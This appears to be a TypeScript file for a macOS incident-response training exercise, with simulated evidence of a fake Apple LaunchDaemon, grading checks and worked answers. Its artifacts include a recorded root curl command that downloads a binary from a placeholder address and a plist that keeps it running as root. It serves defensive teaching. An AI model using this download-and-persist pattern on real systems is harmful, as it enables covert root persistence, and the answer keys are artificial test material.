/**
 * macos-security-fundamentals: the room's signature mission.
 *
 *  - macf-mx1 (SIGNATURE) "Triage a Mac's Launch Items": live-response output from one Mac
 *    (ls, plutil, codesign, xattr and the EDR process record); the learner finds the planted
 *    LaunchDaemon, reads what it runs, as whom, how it is signed and why Gatekeeper never saw it,
 *    then writes the finding and the containment steps.
 */
import type { MissionTask } from "../types";

const MENTOR = "Mei Tran";

export const MACF_MX1: MissionTask = {
  type: "mission",
  id: "macf-mx1",
  heading: "Triage a Mac's Launch Items",
  mentor: MENTOR,
  story: "20 February, 08:10 UTC. MAC-7102, a build Mac shared by the release team, has been making outbound connections every few minutes since last night. Mei opened a live-response session and ran the usual launch-item checks. She hands you the output: \"Find what was planted, what it runs and as whom, and why Gatekeeper never said a word. Then tell me how we take it out without losing the evidence.\"",
  objective: "Find the planted launch item, read what it runs, as whom and how it is signed, and write the finding with the containment steps.",
  artifacts: [
    {
      id: "ls",
      title: "$ sudo ls -l /Library/LaunchDaemons/",
      format: "mono",
      body: [
        "-rw-r--r--  1 root  wheel   745 Feb  3 11:40 com.crowdstrike.falcond.plist",
        "-rw-r--r--  1 root  wheel   612 Jan 14 09:12 com.microsoft.autoupdate.helper.plist",
        "-rw-r--r--  1 root  wheel   503 Feb 19 21:47 com.apple.sysmond.plist",
        "-rw-r--r--  1 root  wheel   688 Dec  2 16:05 com.docker.vmnetd.plist",
      ].join("\n"),
    },
    {
      id: "plist",
      title: "$ plutil -p /Library/LaunchDaemons/com.apple.sysmond.plist",
      format: "mono",
      body: [
        "{",
        "  \"KeepAlive\" => 1",
        "  \"Label\" => \"com.apple.sysmond\"",
        "  \"ProgramArguments\" => [",
        "    0 => \"/Users/Shared/.sysmond/sysmond\"",
        "    1 => \"--interval\"",
        "    2 => \"300\"",
        "  ]",
        "  \"RunAtLoad\" => 1",
        "}",
      ].join("\n"),
    },
    {
      id: "sign",
      title: "$ codesign -dv --verbose=2 on two binaries",
      format: "mono",
      body: [
        "$ codesign -dv --verbose=2 /Users/Shared/.sysmond/sysmond",
        "Executable=/Users/Shared/.sysmond/sysmond",
        "Identifier=sysmond-55554944b1f2a8c13d6e3a1c8f0e7b42",
        "Format=Mach-O thin (arm64)",
        "CodeDirectory v=20400 size=1207 flags=0x20002(adhoc,linker-signed) hashes=32+0 location=embedded",
        "Signature=adhoc",
        "TeamIdentifier=not set",
        "",
        "$ codesign -dv --verbose=2 \"/Library/Application Support/Microsoft/MAU2.0/Microsoft AutoUpdate.app/Contents/MacOS/Microsoft Update Assistant.app\"",
        "Identifier=com.microsoft.autoupdate.helper",
        "Authority=Developer ID Application: Microsoft Corporation (UBF8T346G9)",
        "Authority=Developer ID Certification Authority",
        "Authority=Apple Root CA",
        "TeamIdentifier=UBF8T346G9",
      ].join("\n"),
    },
    {
      id: "edr",
      title: "$ xattr -l /Users/Shared/.sysmond/sysmond, and the EDR process record that wrote it",
      format: "mono",
      body: [
        "$ xattr -l /Users/Shared/.sysmond/sysmond",
        "(no output)",
        "",
        "ProcessRollup2  2026-02-19T21:46:52Z  MAC-7102  user=root  parent=/bin/bash",
        "  CommandLine: curl -s -o /Users/Shared/.sysmond/sysmond http://198.51.100.40/b/sysmond",
      ].join("\n"),
    },
  ],
  steps: [
    {
      kind: "fields", id: "triage", xp: 30,
      prompt: "1. Find the launch item that does not belong, using its name, its folder and its date.\n2. Read what it runs from its plist.\n3. Read the binary's signature.\n4. Explain from the attribute and the EDR record why Gatekeeper never assessed it.",
      artifactIds: ["ls", "plist", "sign", "edr"],
      fields: [
        {
          id: "path", label: "Full path of the planted plist", format: "text",
          accept: ["/Library/LaunchDaemons/com.apple.sysmond.plist"],
          coach: "Apple's own launch items live under /System/Library. Which name claims to be Apple's in the wrong folder?",
          traps: [{ value: "/Library/LaunchDaemons/com.docker.vmnetd.plist", say: "Docker installs its privileged network helper here, and it dates from December. The odd one claims to be Apple's and arrived last night." }],
        },
        {
          id: "as", label: "Account it runs as, and when", format: "choice",
          options: ["The logged-in user, at login", "root, at boot and kept running", "root, only when a user opens it"],
          accept: ["root, at boot and kept running"],
          coach: "Which folder is it in, and what do RunAtLoad and KeepAlive do?",
        },
        {
          id: "sig", label: "How the binary is signed", format: "choice",
          options: ["Developer ID, notarized", "Developer ID, revoked", "Ad-hoc, no Team ID", "Apple platform binary"],
          accept: ["Ad-hoc, no Team ID"],
          coach: "Read Signature and TeamIdentifier.",
        },
        {
          id: "gk", label: "Why Gatekeeper never assessed it", format: "choice",
          options: ["It was notarized, so Gatekeeper skipped it", "No quarantine attribute: curl downloaded it", "LaunchDaemons are exempt from Gatekeeper", "SIP blocked the Gatekeeper check"],
          accept: ["No quarantine attribute: curl downloaded it"],
          coach: "Gatekeeper checks files that carry com.apple.quarantine. Who sets it?",
          traps: [{ value: "LaunchDaemons are exempt from Gatekeeper", say: "The folder is not the reason. Gatekeeper is triggered by the quarantine attribute, which a browser sets and curl does not." }],
        },
      ],
      hint: "Name, folder and date first; then follow ProgramArguments to the binary and ask codesign and xattr about it.",
      where: "The ls dates and names, the plist's ProgramArguments, the codesign Signature line, the empty xattr output and the curl record.",
      worked: "com.apple.sysmond.plist claims Apple's prefix but sits in /Library/LaunchDaemons, and it arrived at 21:47 last night, a minute after root's curl wrote the binary. As a LaunchDaemon with RunAtLoad and KeepAlive it runs as root at boot and restarts if killed. The binary is ad-hoc signed with no Team ID. curl sets no quarantine attribute, so Gatekeeper never had a reason to look.",
      debrief: "Every check you used comes from this room: the folder says root, the signature says nobody vouches for it, and the missing attribute says why the built-in defenses stayed quiet. Writing to /Library/LaunchDaemons also needed root, so the next question is how root was obtained.",
    },
    {
      kind: "report", id: "finding", xp: 35,
      prompt: "Write the finding and the containment steps for Mei. Keep the evidence: collect before you delete.",
      slots: [
        {
          id: "what", label: "Finding", maxWords: 60, placeholder: "MAC-7102: a LaunchDaemon ... runs ... as root ...",
          checks: [
            { label: "The plist", anyOf: ["com.apple.sysmond"] },
            { label: "The binary", anyOf: ["/Users/Shared/.sysmond"] },
            { label: "Runs as root", anyOf: ["root"] },
            { label: "Ad-hoc signature", anyOf: ["ad-hoc", "adhoc"] },
            { label: "Download source", anyOf: ["198.51.100.40"] },
          ],
        },
        {
          id: "contain", label: "Containment, in order", maxWords: 70, placeholder: "Collect ... then launchctl bootout ... then ...",
          checks: [
            { label: "Collects the plist and binary, with a hash", anyOf: ["collect", "copy", "hash", "preserve"] },
            { label: "Unloads the daemon", anyOf: ["bootout", "launchctl"] },
            { label: "Blocks the download address", anyOf: ["block"] },
            { label: "Looks for how root was obtained", anyOf: ["how root", "root access", "privilege", "sudo"] },
          ],
        },
      ],
      solution: {
        slots: {
          what: "MAC-7102 has a planted LaunchDaemon, com.apple.sysmond.plist, running /Users/Shared/.sysmond/sysmond as root at boot with KeepAlive. The binary is ad-hoc signed and was downloaded by root with curl from 198.51.100.40 at 21:46, so it has no quarantine attribute.",
          contain: "Collect and hash the plist and the binary, then run launchctl bootout system on the plist, remove both files, block 198.51.100.40, and investigate how root was obtained (sudo logs, other admin activity on MAC-7102).",
        },
      },
      hint: "What, where, as whom, signed how, from where. Then: collect, unload, remove, block, and ask how root happened.",
      where: "Your field answers and the eighth reading on LaunchAgents and LaunchDaemons.",
      worked: "Finding: com.apple.sysmond.plist in /Library/LaunchDaemons runs /Users/Shared/.sysmond/sysmond as root at boot; ad-hoc signed; curl from 198.51.100.40, no quarantine.\nContainment: collect and hash both files, launchctl bootout system, remove, block 198.51.100.40, find how root was obtained.",
      debrief: "Unloading before collecting would have left nothing to analyze, and deleting the plist without bootout would leave the process running until reboot. The last item matters most: whoever had root to plant this can plant it again.",
    },
  ],
};
